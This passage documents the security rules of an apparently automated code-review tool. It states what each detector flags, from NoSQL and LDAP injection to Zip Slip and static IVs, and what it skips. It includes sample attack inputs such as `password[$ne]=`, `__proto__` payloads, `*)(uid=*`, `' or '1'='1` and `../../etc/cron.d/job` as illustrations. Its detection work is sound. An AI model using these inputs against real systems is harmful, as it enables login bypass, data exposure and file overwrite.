| PHPStan, PHP_CodeSniffer, Psalm | `@phpstan-ignore-line`, `@phpstan-ignore-next-line`, `phpcs:ignoreFile`, `phpcs:ignore` or `phpcs:disable` with no sniff, `@codingStandardsIgnoreFile`, `@psalm-suppress all` | `@phpstan-ignore argument.type`, `phpcs:ignore Generic.Files.LineLength` |

Only added lines are checked, and each marker only counts in files of its own language: ESLint and TypeScript markers in JavaScript and TypeScript sources, Python markers in `.py` and `.pyi` files, and so on. A `#noqa` inside a URL in a `.ts` file is not a suppression, and documentation that quotes these markers is never reported.

In Python, some lines leave a bare marker only one check to turn off, and are not reported:

- Import lines, as in `from .models import *  # noqa` or `import yaml  # type: ignore`. There a `# noqa` keeps a re-export (F401) or an import below code (E402), and a `# type: ignore` covers a module without type stubs.
- A `# noqa` after text in a comment, as in `# See https://...  # noqa`, and on the line that closes a long triple-quoted string. Both can only cover the line's length (E501).

`# flake8: noqa` and a `# type: ignore` on a line of its own turn off checks for the whole file, and are still reported, as is a `# noqa` on the line that opens a string.

## Risky APIs

### `rules.riskyApis.enabled`

The `risky-api` rule warns, with the first line number, when a pull request adds a call that runs a string as code, starts a shell, deserializes untrusted data, or writes raw HTML. These calls are not wrong in themselves, but a reviewer should check where their input comes from.

| Language | Reported | Not reported |
| --- | --- | --- |
| JavaScript, TypeScript | `eval(...)` and `window.eval(...)`, `new Function(...)`, `exec` and `execSync` from `child_process` (bare, or as `cp.`, `childProcess.`, or `child_process.`), a `shell: true` option, `dangerouslySetInnerHTML`, assignments to `innerHTML` or `outerHTML`, `document.write` | `pattern.exec(input)`, `execFile(...)`, `textContent =`, comparisons such as `innerHTML === x` |
| Python | `eval(...)`, `exec(...)`, `pickle`, `marshal`, and `shelve` loads, `yaml.load` and `yaml.load_all` without a safe loader on the same line, `yaml.unsafe_load`, `shell=True`, `os.system`, `os.popen` | `model.eval()`, `yaml.safe_load`, `yaml.load(..., Loader=yaml.SafeLoader)`, `json.loads`, `shell=False` |
| Go | `exec.Command` that runs a shell with a command string, such as `sh -c`, `/bin/bash -lc`, `cmd /C`, or `powershell -Command`, and `template.HTML(...)` | `exec.Command("git", "status")` |
| Ruby | `eval`, `instance_eval`, `class_eval`, and `module_eval` with a string, heredoc, or variable, `system`, `exec`, and `spawn` with a single command string, including `Kernel.` and `Process.` calls, but not with the command and its arguments as separate strings, which run without a shell, `%x(...)` and backticks with interpolation outside a string literal, `Marshal.load`, `YAML.unsafe_load`, `.html_safe`, `raw(...)` | `calculator.eval(...)`, `def eval`, `class_eval do ... end`, `YAML.safe_load` |
| Java, Kotlin | `Runtime.getRuntime().exec(...)`, `ProcessBuilder` that runs a shell with a command string, `ObjectInputStream`, `XMLDecoder` | `new ProcessBuilder("git", "status")` |
| C# | `Process.Start` or `ProcessStartInfo.FileName` with `cmd`, `powershell`, `sh`, or `bash`, `BinaryFormatter` and the other unsafe .NET deserializers, `Html.Raw(...)` | `Process.Start("git", "status")`, `JsonSerializer.Deserialize`, `Html.Encode` |
| Swift | a `Process` that runs `/bin/sh`, `/bin/bash`, or `/bin/zsh`, `NSKeyedUnarchiver.unarchiveObject`, `NSUnarchiver`, `evaluateJavaScript` with string interpolation | `/usr/bin/git`, `JSONDecoder`, `evaluateJavaScript` with a fixed string |
| PHP | `eval(...)`, `exec`, `shell_exec`, `system`, `passthru`, `popen`, `proc_open`, `unserialize(...)` | `$runner->exec(...)`, `Foo::exec(...)`, `function exec(...)`, `json_decode(...)` |

Only added lines are checked, and lines that define a function or method with one of these names, such as `def eval(self):` or a class method `exec(command) {`, are not reported. Neither are comment lines, text inside Python's triple-quoted strings, such as a docstring that mentions ``eval()``, and lines over 1,000 characters, which hold minified or bundled code. Files matched by `rules.missingTests.testGlobs` are skipped, because tests call these on purpose with fixed input, and only source files of the languages above are scanned.

## Unescaped HTML

### `rules.unescapedHtml.enabled`

The `unescaped-html` rule reads added lines in templates and source files and reports one warning per file where a value is written into the page without HTML escaping. If the value holds user input, it can run scripts in the page (cross-site scripting).

| Engine | Forms read |
| --- | --- |
| Vue | `v-html="..."`, in `.vue`, HTML, and script files |
| Svelte | `{@html ...}` |
| Angular | `bypassSecurityTrustHtml`, `Script`, `Style`, `Url`, and `ResourceUrl`. `[innerHTML]` is not reported, since Angular sanitizes it. |
| Jinja, Django, Nunjucks, Twig | `{{ value\|safe }}`, `{{ value\|raw }}`, `{% autoescape off %}`, `{% autoescape false %}` |
| Handlebars and Mustache | `{{{ value }}}`, `{{& value }}` |
| EJS | `<%- value %>` |
| Blade | `{!! $value !!}` |
| ERB, Haml, Slim | `<%== value %>`, `!= value`, `== value` |
| Pug | `!= value`, `!{value}` |
| Thymeleaf | `th:utext="${...}"` |
| JSP | `<c:out ... escapeXml="false"/>` |
| Python | `mark_safe(...)`, `SafeString(...)`, `Markup(...)`, `autoescape=False` |

`risky-api` already reports React's raw HTML prop, `innerHTML`, Rails' `html_safe` and `raw`, `Html.Raw`, and Go's `template.HTML`, so this rule leaves them out.

These are not reported:

- Text written in the template, translated or not, such as `v-html="'<br>'"`, `mark_safe("<br>")`, or `{{ _('<b>Note</b>')|safe }}`.
- Values another step already escaped, such as `{{ data | tojson | safe }}` or Django's `{{ field.help_text|safe }}`, which the developer writes. `Markup("<b>%s</b>") % name` escapes `name`, and `format_html` is not reported.
- Layouts and includes: Handlebars' `{{{body}}}`, EJS's `<%- include(...) %>`, and EJS templates that generate other files, such as `app.js.ejs`. Thymeleaf's `#{...}` messages.
- Comment lines, lines marked `# nosec` or `nosemgrep`, documentation and files under `doc/` or `docs/`, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

## Timing-Unsafe Comparison

### `rules.timingUnsafeComparison.enabled`

The `timing-unsafe-comparison` rule reads added lines in source files and reports one warning per file where a signature, HMAC, token, or API key is compared with an operator or method that stops at the first character that differs: `==`, `===`, `!=`, `!==`, `equals`, `Equals`, `SequenceEqual`, `Objects.equals`, `Arrays.equals`, `bytes.Equal`, or `strcmp`. An attacker who can time the check can find the expected value one character at a time, as in `if (signature !== expected)` in a webhook handler or `if req.headers.get("X-Api-Key") != settings.API_KEY`.

A side counts as secret when a word of a name in it is `signature`, `sig`, `hmac`, `token`, `secret`, `apikey`, `csrf`, or `otp`, or two words are `api key`, `access key`, `secret key`, or `auth key`, as in `req.headers['x-hub-signature-256']`, `params[:token]`, or `ENV['WEBHOOK_SECRET']`.

These are not reported:

- Lines that already use a constant-time comparison: `crypto.timingSafeEqual`, `hmac.compare_digest`, `secure_compare`, `subtle.ConstantTimeCompare`, `MessageDigest.isEqual`, `CryptographicOperations.FixedTimeEquals`, or `hash_equals`.
- Comparisons with fixed values, such as `null`, `undefined`, `None`, numbers, text, `TOKEN_LENGTH`, or enum members such as `JsonToken.START_OBJECT`. Constants named like a secret, such as `API_KEY` or `WEBHOOK_SECRET`, still count.
- Names about a token rather than its value, such as `token.length`, `len(token)`, `typeof token`, `tokenType`, `token.type`, `nextToken`, `pageToken`, or `CancellationToken`, and OpenID nonces, which are not secret.
- `equals` methods that compare one field of two objects, such as `Objects.equals(this.token, that.token)`.
- The same field of two stored objects, or of two versions of one, such as `existing.token !== gift.token`, `a.refreshToken === b.refreshToken`, or `this.previous('secret') !== this.get('secret')`, unless a side reads the request, as in `invite.token !== query.token`. One function applied to two values, as in `_hmac(key, a) != _hmac(key, b)`, is still reported.
- `JSON.stringify(...)` on both sides, Babel's and TypeScript's re-export helpers (`exports[key] === _token[key]`), React Compiler's memo cache (`$[8] !== token`), and mocks and test values such as `mockAccessTokenExpiredError`.
- PHP methods about a token, such as `$token->getLine()`, which are read like `token.getLine()`.
- Files of lexers, parsers, compilers, tokenizers, scanners, and grammars, whose tokens are pieces of text.
- Comment lines, lines marked `# nosec` or `nosemgrep`, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

The comparisons are found before redaction, which rewrites lines such as `if token == expected_token`, and only their line numbers are kept.

## postMessage Origin

### `rules.postMessageOrigin.enabled`

The `postmessage-origin` rule reads added lines in JavaScript, TypeScript, Vue, Svelte, and HTML files and reports one warning per file with either of these:

- A `postMessage` call to another window, such as `parent`, `top`, `opener`, an iframe's `contentWindow`, or a popup, with `*` as the target origin: `postMessage(data, "*")` or `postMessage(data, { targetOrigin: "*" })`. The data reaches whatever page is loaded in that window at the time, which may have navigated elsewhere.
- A message listener on the window, `window.addEventListener("message", ...)` or `window.onmessage = ...`, whose handler never checks who sent the message. Any website that can open or frame the page can send it messages.

A handler counts as checking the sender when, within 25 lines of its start, it reads `origin`, compares `event.source`, uses `isTrusted` or a list of allowed origins, or passes the event to a helper such as `sanitize(e, origin)`, `validateMessage(event)`, or `isTrustedMessage(event)`. A handler passed by name, such as `handleMessage` or `this.onMessage`, is read where the patch defines it; when the patch does not define it, it is not reported.

These are not reported:

- A window posting to itself, such as `window.postMessage(token, "*")` in a `setImmediate` polyfill.
- Workers, `MessagePort`s, `BroadcastChannel`s, and WebSockets, which also receive `message` events but not from other websites: `worker.postMessage(data, [buffer])`, `port.onmessage`, `socket.addEventListener("message", ...)`, and bare `addEventListener("message", ...)` in worker files.
- Comment lines, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

## NoSQL Injection

### `rules.nosqlInjection.enabled`

The `nosql-injection` rule reads added lines in JavaScript, TypeScript, Python, and PHP files and reports one warning per file with either of these:

- A MongoDB query whose filter is a request body or query string, or holds a value from one. Express and Koa turn `password[$ne]=` in a query string, and `{"password": {"$ne": null}}` in a JSON body, into objects, so `User.findOne({ email: req.body.email, password: req.body.password })` finds a user without the password. PyMongo and the PHP driver behave the same with `request.json` and `$_POST`.
- A `$where` expression built from text, such as `` { $where: `this.owner == '${owner}'` } `` or `"this.a == '" + value + "'"`, which runs as JavaScript on the database.

| Library | Queries read | Request values |
| --- | --- | --- |
| Mongoose and the Node.js driver | `find`, `findOne`, `findOneAndUpdate`, `findOneAndDelete`, `findOneAndReplace`, `updateOne`, `updateMany`, `deleteOne`, `deleteMany`, `replaceOne`, `countDocuments`, `count`, `exists`, `distinct`, `where` | `req.body`, `req.query`, `ctx.request.body`, `ctx.query` |
| PyMongo and Motor | `find`, `find_one`, `find_one_and_update`, `find_one_and_delete`, `find_one_and_replace`, `update_one`, `update_many`, `delete_one`, `delete_many`, `replace_one`, `count_documents`, `distinct` | `request.json`, `request.get_json()`, `request.data`, `json.loads(request...)` |
| MongoDB PHP library | `->find`, `->findOne`, and the other collection methods | `$_GET`, `$_POST`, `$_REQUEST`, `$_COOKIE`, `$request->input(...)` |

The rule follows values a few lines apart: names destructured from the request, as in `const { email, password } = req.body` followed by `findOne({ email, password })`, and objects taken from it, as in `data = request.get_json()` followed by `find_one({"token": data["token"]})`. A filter written over several lines is read up to 12 lines.

These are not reported:

- Values cast to text or matched with `$eq`: `String(req.body.email)`, `str(...)`, `(string) $_POST[...]`, `{ email: { $eq: req.body.email } }`, `ObjectId(...)`, and numbers.
- Values passed through any other function first, such as a validator or `launder.string(...)`, except `JSON.parse`, `EJSON.parse`, `qs.parse`, and `json.loads`, which return objects.
- Route parameters (`req.params`) and Flask's `request.args` and `request.form`, which are always text.
- `findById`, which casts its argument, and arrays' `find`, which takes a function.
- Calls on a service or repository, such as `service.updateMany(req.body.keys)` in Directus, `getService("user").exists(...)` in Strapi, `app.service("users").find(...)` in Feathers, or `this.usersService.find(...)`. These layers take keys or their own query format and validate it. A model named `Service` is still read.
- Filters wrapped in `where`, as in `User.findOne({ where: { email: req.body.email } })`. Sequelize, TypeORM, and Prisma use this form, and do not read `$ne` from a plain object.
- Comment lines, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

Sanitizing middleware, such as express-mongo-sanitize, or Mongoose's `sanitizeFilter` option also prevents this; the rule cannot see them, so disable it when every request passes through one.

## Template Injection

### `rules.templateInjection.enabled`

The `template-injection` rule reports a high-risk finding per file where a template is compiled from text that comes from the request. Template engines run the expressions in a template, so a request that writes `{{ ... }}` or `<%= ... %>` into the template text runs code on the server (server-side template injection).

| Language | Calls read, and the argument that holds the template text |
| --- | --- |
| Python | `render_template_string`, `Template` (Jinja and Mako), and `.from_string`: the first |
| JavaScript and TypeScript | `ejs.render`, `ejs.compile`, `Handlebars.compile`, `pug.render`, `pug.compile`, `nunjucks.renderString`, `env.renderString`, `_.template`, `doT.template`: the first |
| Ruby | `ERB.new`, `Erubi::Engine.new`, `Haml::Engine.new`, `Slim::Template.new`, `Tilt::*Template.new`: the first; `render inline:` |
| PHP | Twig's `->createTemplate`, `Blade::render`: the first; Smarty's `->fetch("string:...")` and `->display("string:...")` |
| Java and Kotlin | `Velocity.evaluate`: the fourth; FreeMarker's `new Template(name, new StringReader(...))` |
| Go | `template.New(...).Parse` in `text/template` and `html/template`: the first |

The template text counts as coming from the request when it holds a request value that `untrusted-input` recognizes, or, in Java, `request.getParameter`, `getHeader`, `getQueryString`, `getReader`, or `getInputStream`. It also counts when it holds a name assigned from one up to 30 lines before, directly or through other names, as in `name = request.args.get("name")` followed by `render_template_string("<h1>" + name + "</h1>")`, or `const { template } = req.body`.

These are not reported:

- Request values passed only as template variables, such as `render_template_string(PAGE, name=request.args["name"])` or `ejs.render(template, { name: req.query.name })`.
- Templates read from files or written as fixed text, and Python's `string.Template`, which only substitutes values.
- A name assigned from the request and then reassigned from something else.
- Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

## Prototype Pollution

### `rules.prototypePollution.enabled`

The `prototype-pollution` rule reads added lines in JavaScript and TypeScript files and reports one warning per file with either of these. Both let input such as `{"__proto__": {"isAdmin": true}}`, which `JSON.parse` returns as an ordinary key, add properties to `Object.prototype` and so to every object in the process.

- A recursive merge, extend, assign, or clone function the patch adds, named with a word such as `merge`, `extend`, `assign`, `deep`, `clone`, `copy`, `defaults`, or `mixin`, that loops over an object's keys, writes into its target by key, and goes down into one of the target's keys, by calling a copy function on `target[key]` or storing a call to itself in `target[key]`, without checking for the keys `constructor` or `prototype` or calling a helper such as `isSafeKey`. The target is the first parameter, or `arguments[0]` in jQuery-style functions. Skipping only `__proto__` is not enough: `{"constructor": {"prototype": ...}}` reaches the same place.
- An assignment through two keys, such as `config[section][key] = value`, where a key comes from the request, directly or through a name assigned from it up to 30 lines before. Checking either key against `__proto__` is enough here.

These are not reported:

- Merges that write into a new object, such as `const out = {}`, or into a copy, such as `target = { ...target }`, and shallow copies that do not go down into the target's keys.
- Calls to maintained libraries, such as lodash's `merge` and `set`, jQuery's `extend`, or deepmerge, whose current versions skip these keys. Keep them up to date.
- Comment lines, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

## LDAP and XPath Injection

### `rules.ldapXpathInjection.enabled`

The `ldap-xpath-injection` rule reads added lines in Java, Kotlin, Scala, Python, PHP, JavaScript, TypeScript, C#, Go, and Ruby files and reports one warning per file where a value is inserted into the text of an LDAP filter or an XPath expression. A username such as `*)(uid=*` turns `(uid=...)` into a filter that matches every user, and a name such as `' or '1'='1` turns `//user[name='...']` into an expression that selects every user.

A line counts when all of these hold:

- It holds text shaped like an LDAP filter, such as `(uid=` or `(&(objectClass=person)(cn=`, or like an XPath predicate, such as `//user[`, `[name=`, `[@id=`, or `[contains(`.
- A value is inserted into that text: concatenation with `+`, a Python f-string, `%` or `.format()`, a JavaScript template literal, `fmt.Sprintf`, `String.format`, or `sprintf`, Ruby's `#{...}`, PHP's `"$name"` or `.` concatenation, or C#'s `$"{...}"`.
- The text reaches a query on the same line, or through a name it is assigned to that a query receives within 20 lines.

| Query | Calls read |
| --- | --- |
| LDAP | `search`, `search_s`, `search_ext_s`, and `searchForObject` (JNDI, python-ldap, ldap3, ldapjs, Spring LDAP), `authenticate`, `ldap_search`, `ldap_list`, and `ldap_read` (PHP), `new DirectorySearcher(...)` and `.Filter =` (.NET), `ldap.NewSearchRequest` (Go), `new SearchRequest(...)` (UnboundID), and a `filter:` option |
| XPath | `xpath` and `at_xpath` (lxml, Nokogiri), `evaluate`, `compile`, `query`, and `select` on an XPath object (Java's `XPath`, PHP's `DOMXPath`, the `xpath` package), `XPath.first`, `match`, and `each` (REXML), `SelectNodes` and `SelectSingleNode` (.NET), and `document.evaluate` |

These are not reported:

- Values passed through an escaping function on the same line, such as `escape_filter_chars`, `ldap_escape`, `ldap.EscapeFilter`, `LdapEncoder.filterEncode`, `encodeForLDAP`, or `encodeForXPath`, and filters built with filter objects, such as Spring's `EqualsFilter` or UnboundID's `Filter.createEqualityFilter`.
- JNDI filter arguments, as in `ctx.search(base, "(uid={0})", new Object[] { username }, controls)`, and bound XPath variables, as in `tree.xpath("//user[name=$name]", name=name)`.
- CSS selectors, such as jQuery's `.find('[data-tab=' + id + ']')`, and text that never reaches a query.
- Comment lines, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

## Upload File Names

### `rules.uploadFilename.enabled`

The `upload-filename` rule reports one warning per file where an uploaded file is written, moved, or placed in a path under the name the client sent. That name can hold `../` to leave the upload directory, replace another file with the same name, or end in `.php`, `.jsp`, or `.html`, so the server runs or serves it.

| Framework | Client's file name | Calls read |
| --- | --- | --- |
| Flask and Werkzeug | `.filename` of `request.files[...]`, or of a name assigned from it | `.save`, `os.path.join`, `open`, `Path`, `shutil.move`, `shutil.copy`, `os.rename` |
| multer and express-fileupload | `.originalname`, `req.files.<field>.name`, or `.name` of a name assigned from `req.files` | `path.join`, `path.resolve`, `fs.writeFile`, `fs.createWriteStream`, `fs.rename`, `fs.copyFile`, `.mv`, and multer's `cb(null, ...)` |
| PHP and Laravel | `$_FILES[...]['name']`, `->getClientOriginalName()` | `move_uploaded_file`, `copy`, `file_put_contents`, `fopen`, `->move`, `->storeAs` |
| Spring and the Servlet API | `getOriginalFilename()`, `getSubmittedFileName()` | `new File`, `Paths.get`, `Path.of`, `.resolve`, `.transferTo`, `Files.copy`, `new FileOutputStream` |
| Go | `.Filename` of a `multipart.FileHeader` | `os.Create`, `os.OpenFile`, `os.WriteFile`, `filepath.Join`, `path.Join`, gin's `SaveUploadedFile` |
| ASP.NET Core | `.FileName` of an `IFormFile` parameter or loop variable, or of `Request.Form.Files[...]` | `Path.Combine`, `File.Create`, `File.OpenWrite`, `File.Move`, `new FileStream` |
| Rails and Rack | `.original_filename` | `File.join`, `File.open`, `File.write`, `FileUtils.mv`, `FileUtils.cp`, `Rails.root.join`, `IO.copy_stream` |

The name is followed through names assigned from it up to 20 lines before, as in `name = f.filename` followed by `os.path.join(UPLOADS, name)`. Django's `request.FILES` is a request value that `untrusted-input` already reports in file paths.

These are not reported:

- Names reduced to their last part: `secure_filename`, `get_valid_filename`, `os.path.basename`, `path.basename`, `basename`, `pathinfo`, `FilenameUtils.getName`, `Paths.get(...).getFileName()`, `filepath.Base`, `Path.GetFileName`, `File.basename`, and by hand, as in `name.substring(name.lastIndexOf('/') + 1)` or `name.split('/').pop()`.
- Names the server makes, with `uuid`, `randomUUID`, `nanoid`, `randomBytes`, `Date.now()`, `uniqid`, `Str::random`, `->hashName()`, `UUID.randomUUID`, `Guid.NewGuid`, `Path.GetRandomFileName`, or `SecureRandom`, even when they keep the original extension.
- The client's name used only as data, such as in a response or a database row.
- Comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

## Reflected XSS

### `rules.reflectedXss.enabled`

The `reflected-xss` rule reports one warning per file where a value from the request is written straight into an HTML response. A link that puts `<script>` in that value runs the script for whoever opens it. Templates usually escape values; this rule reads the code that writes the response body by hand.

| Framework | Writes read |
| --- | --- |
| Express | `res.send`, `res.write`, `res.end`; Express sends text as HTML |
| Flask and Django | `HttpResponse`, `make_response`, `Response`, and a `return` in a function under `@app.route` (or `@bp.get` and the like), or one that returns HTML text |
| PHP | `echo`, `print`, `<?=`, `printf`, including `<?php echo ... ?>` inside HTML |
| Go's net/http | `fmt.Fprintf(w, ...)`, `fmt.Fprint(w, ...)`, `w.Write`, `io.WriteString(w, ...)`; the body's type is sniffed, so text that starts with `<` is served as HTML |
| Servlets and JSP | `response.getWriter().print`, `println`, `write`, and `out.print` in scriptlets |
| ASP.NET | `Response.Write`, `Response.WriteAsync`, and `Content(..., "text/html")` |

Request values are the ones `untrusted-input` recognizes, plus `request.getParameter` and `getHeader` in servlets, `$_SERVER['PHP_SELF']`, `REQUEST_URI`, `QUERY_STRING`, `HTTP_REFERER`, and `HTTP_USER_AGENT` in PHP, and `Request.QueryString[...]` in ASP.NET. A name counts when it is assigned a request value directly or text built from one, up to 20 lines before, as in `const { q } = req.query` or `name = request.args.get("name")`; the result of a call that receives a request value, such as `serializer = get_serializer(data=request.data)`, does not.

These are not reported:

- Values escaped on the same line, such as with `escape`, `escapeHtml`, `html.escape`, `markupsafe.escape`, `htmlspecialchars`, `htmlentities`, `esc_html`, `html.EscapeString`, `Encode.forHtml`, `HtmlUtils.htmlEscape`, `HtmlEncode`, or `HtmlEncoder.Default.Encode`, sanitized with DOMPurify, bleach, or nh3, or turned into numbers.
- Rendered templates, as in `Response(render_template("page.html", q=q))`.
- JSON and plain-text responses: `res.json`, `jsonify`, `JsonResponse`, `json_encode`, a returned `dict` or list in Flask, and responses that name `application/json` or `text/plain` on the same line.
- Python returns outside a route that do not return HTML text, such as a helper's `return request.args.get("page", 1)`.
- Comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

## Log Injection

### `rules.logInjection.enabled`

The `log-injection` rule reports one warning per file where a value from the request is written into the text of a log or console line. A value with a line break in it, such as `alice\n2026-10-30 INFO Login succeeded for admin`, adds a fake entry to a plain-text log, which can hide an attack or mislead whoever reads the log later.

It reads the same log and console calls as `secret-logging`, in JavaScript, TypeScript, Python, Ruby, Go, Java, Kotlin, C#, and PHP, with these request values: Express and Koa `req.query`, `req.body`, and `req.cookies`; Flask and Django `request.args`, `form`, `values`, `json`, `get_json()`, `data`, `GET`, `POST`, and `COOKIES`; Rails `params[...]`; PHP `$_GET`, `$_POST`, `$_REQUEST`, and `$_COOKIE`; Go `r.URL.Query()`, `r.FormValue`, and `r.PostFormValue`; ASP.NET `Request.Query`, `Form`, and `Cookies`; and servlet `request.getParameter`. A name counts when it is assigned one of them up to 20 lines before, as in `const { username } = req.body` or `username = request.form["username"]`; the result of a call that receives one does not.

These are not reported:

- Structured fields, such as pino's `logger.info({ username }, "failed login")`, which JSON loggers write with line breaks escaped, and whole request objects, such as `console.log(req.query)`, which are written with `util.inspect` or `repr`.
- Values with line breaks removed or quoted on the same line: `.replace(/[\r\n]/g, "")`, `repr()`, `%r`, `!r`, Go's `%q`, `strconv.Quote`, `JSON.stringify`, `json.dumps`, `StringEscapeUtils.escapeJava`, `Encode.forJava`, or a helper named `sanitize`, `escape`, `encode`, `clean`, or `strip`.
- The request's URL, method, path, and headers, which cannot hold a raw line break, and route parameters, which are usually IDs the router matched.
- Names that only appear inside the text of a string, comment lines, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

## Static IVs

### `rules.staticIv.enabled`

The `static-iv` rule reports one warning per file where data is encrypted or decrypted with an IV or nonce that is the same every time. With CBC, a fixed IV shows which messages start with the same bytes. With GCM, CTR, or ChaCha20, reusing a nonce with the same key reveals the XOR of the plaintexts, and with GCM lets anyone who sees two messages forge new ones.

| Library | IV read |
| --- | --- |
| Node.js crypto | the third argument of `createCipheriv` and `createDecipheriv` |
| WebCrypto | the `iv` of `crypto.subtle.encrypt` and `decrypt`, including the shorthand `{ name: "AES-GCM", iv }` |
| pyca/cryptography | the argument of `modes.CBC`, `GCM`, `CTR`, `CFB`, `OFB`, and `XTS` |
| PyCryptodome | the third argument of `AES.new`, `DES3.new`, and `ChaCha20.new`, and `iv=` or `nonce=` |
| Java and Kotlin | `new IvParameterSpec(...)` and the second argument of `new GCMParameterSpec(...)` |
| Go | the second argument of `cipher.NewCBCEncrypter`, `NewCTR`, `NewCFBEncrypter`, and `NewOFB`, and the nonce of an AEAD's `Seal` and `Open` |
| .NET | `.IV = ...` and the second argument of `CreateEncryptor` and `CreateDecryptor` |
| PHP | the fifth argument of `openssl_encrypt` and `openssl_decrypt`, and the nonce of `sodium_crypto_secretbox` |
| Ruby | `cipher.iv = ...` |

An IV counts as fixed when it is text, as in `"1234567890123456"` or `"...".getBytes()`; a byte literal, as in `b"..."`, `Buffer.from("...")`, `[]byte("...")`, or `Encoding.UTF8.GetBytes("...")`; a list of numbers; or a zeroed buffer, as in `Buffer.alloc(16)`, `new Uint8Array(12)`, `new byte[16]`, `make([]byte, 16)`, `bytes(16)`, or `b"\x00" * 16`. A name counts when it is assigned one of these up to 60 lines before and never filled with random bytes in between, as Java's `private static final byte[] IV = "...".getBytes()` is.

These are not reported:

- IVs made or filled with random bytes: `crypto.randomBytes`, `getRandomValues`, `randomFill`, `os.urandom`, `secrets.token_bytes`, `get_random_bytes`, `SecureRandom.nextBytes`, `io.ReadFull(rand.Reader, ...)`, `rand.Read`, `RandomNumberGenerator`, `GenerateIV()`, `random_bytes`, `openssl_random_pseudo_bytes`, `random_iv`, and the like, and calls that let the library pick one, such as `AES.new(key, AES.MODE_GCM)`.
- IVs read back from the ciphertext when decrypting, such as `input.slice(0, 16)` or `Arrays.copyOfRange(data, 0, 16)`.
- Comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

## Plaintext Passwords

### `rules.plaintextPassword.enabled`

The `plaintext-password` rule reports a high-risk finding per file where the password a user typed is compared directly with a stored password. A comparison that works means the database holds passwords as they were typed, so anyone who reads the database, a backup, or a log of it has every user's password, which many users also use elsewhere.

A line counts when `==`, `===`, `!=`, `!==`, `equals`, `Equals`, `Objects.equals`, `String.Equals`, `strcmp`, or `hash_equals` compares these two:

- A stored password: a `password`, `passwd`, `pwd`, or `pass` field read from a record, such as `user.password`, `row["password"]`, `user.get("password")`, `$user->password`, `$user['password']`, `user.getPassword()`, `account.Password`, or `this.password` in a model's own method.
- The password the user typed: a request value, such as `req.body.password`, `request.form["password"]`, `params[:password]`, `$_POST["password"]`, or `request.getParameter("password")`, or a parameter or variable named `password`, `plainPassword`, `rawPassword`, `candidate`, `enteredPassword`, `providedPassword`, and the like.

These are not reported:

- Lines that hash or verify, with bcrypt, scrypt, Argon2, PBKDF2, `check_password`, `checkpw`, `password_verify`, `matches`, `PasswordHasher`, passlib, or any function named for hashing, verifying, or comparing.
- Hashed fields and other fields about a password, such as `passwordHash`, `password_digest`, `encrypted_password`, `confirmPassword`, `passwordConfirmation`, `oldPassword`, `newPassword`, `password.length`, or `passwordPolicy`.
- Fields of the request or a form compared with each other, as in `req.body.password !== req.body.confirmPassword`, checks such as `user.password === undefined` or `typeof user.password !== "string"`, and equals methods that compare `self.password` with `other.password`.
- Comment lines, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

## Admin Route Access

### `rules.adminRouteAuth.enabled`

The `admin-route-auth` rule reports one warning per file that registers a route for administration or internal tools with no authentication or role check in sight. Anyone who finds the URL, which is often easy to guess, can use it.

A route counts when its path starts with `/admin`, `/administrator`, `/superadmin`, `/superuser`, `/backoffice`, `/staff`, `/internal`, `/manage`, `/management`, or `/sudo`, optionally after `/api` and a version such as `/v1`, and nothing checks the caller:

| Framework | Routes read | Checks that count |
| --- | --- | --- |
| Express, Koa, Fastify, Hono | `app`, `router`, `server`, `fastify`, and `api` `.get`, `.post`, `.put`, `.patch`, `.delete`, `.all`, `.use`, `.route` | middleware before the handler named for a check, such as `requireAdmin`, `authenticate`, `passport.authenticate(...)`, `isLoggedIn`, `checkRole(...)`, or `ensureAuth` |
| Flask and Quart | `@app.route`, `@bp.route`, `@app.get`, and the like | decorators such as `@login_required`, `@roles_required`, `@jwt_required`, `@admin_required`, or `@permission_required` |
| Go | `http.HandleFunc`, and `GET`, `POST`, `Group`, `Handle`, and the like in gin, echo, chi, and fiber | middleware or a wrapper named for a check, such as `requireAdmin(handler)` or `AuthRequired()` |
| Laravel | `Route::get`, `post`, `resource`, and the like | `->middleware('auth')` on the route, or an enclosing `Route::middleware([...])->group(...)` |

A check also counts when it covers the whole file, such as `router.use(authenticate)`, `app.use('/admin', requireAdmin, adminRouter)`, a gin group created with an auth middleware, Flask's `@bp.before_request`, Rails' `before_action`, or Fastify's `onRequest` hook, or when the first lines of the handler check the user, such as `if (!req.user?.isAdmin) return res.status(403).end()` or `if not current_user.is_admin: abort(403)`.

A new file shows everything that could protect its routes. In a changed file, protection may sit outside the patch, such as a router mounted behind an auth middleware in another file, so an unguarded admin route only counts there when another route in the patch is guarded.

Spring, Django, and Rails usually protect routes in central configuration, such as a `SecurityFilterChain`, `admin.site`, or a base controller, so their routes are not read. Test files matched by `rules.missingTests.testGlobs`, fixture directories, and comment lines are skipped.

## Archive Extraction

### `rules.zipSlip.enabled`

The `zip-slip` rule reports one warning per file that writes the entries of a zip or tar archive to a path built from each entry's own name, without checking that the path stays in the destination directory. An entry named `../../etc/cron.d/job`, or with an absolute path, is then written outside it, over any file the process can write (Zip Slip).

| Language | Entry names read | Paths read |
| --- | --- | --- |
| JavaScript, TypeScript | `entry.path`, `entry.name`, `header.name` (unzipper, tar-stream, node-stream-zip), `entryName` (adm-zip) | `path.join`, `path.resolve`, `fs.writeFile`, `fs.createWriteStream`, `fs.mkdir` |
| Python | `member.name` (tarfile), `info.filename` (zipfile), and the names `namelist()` and `getnames()` list | `os.path.join`, `open`, `Path`, `joinpath` |
| Go | `f.Name` of a `*zip.File`, `hdr.Name` of a `*tar.Header` | `filepath.Join`, `path.Join`, `os.Create`, `os.OpenFile`, `os.MkdirAll` |
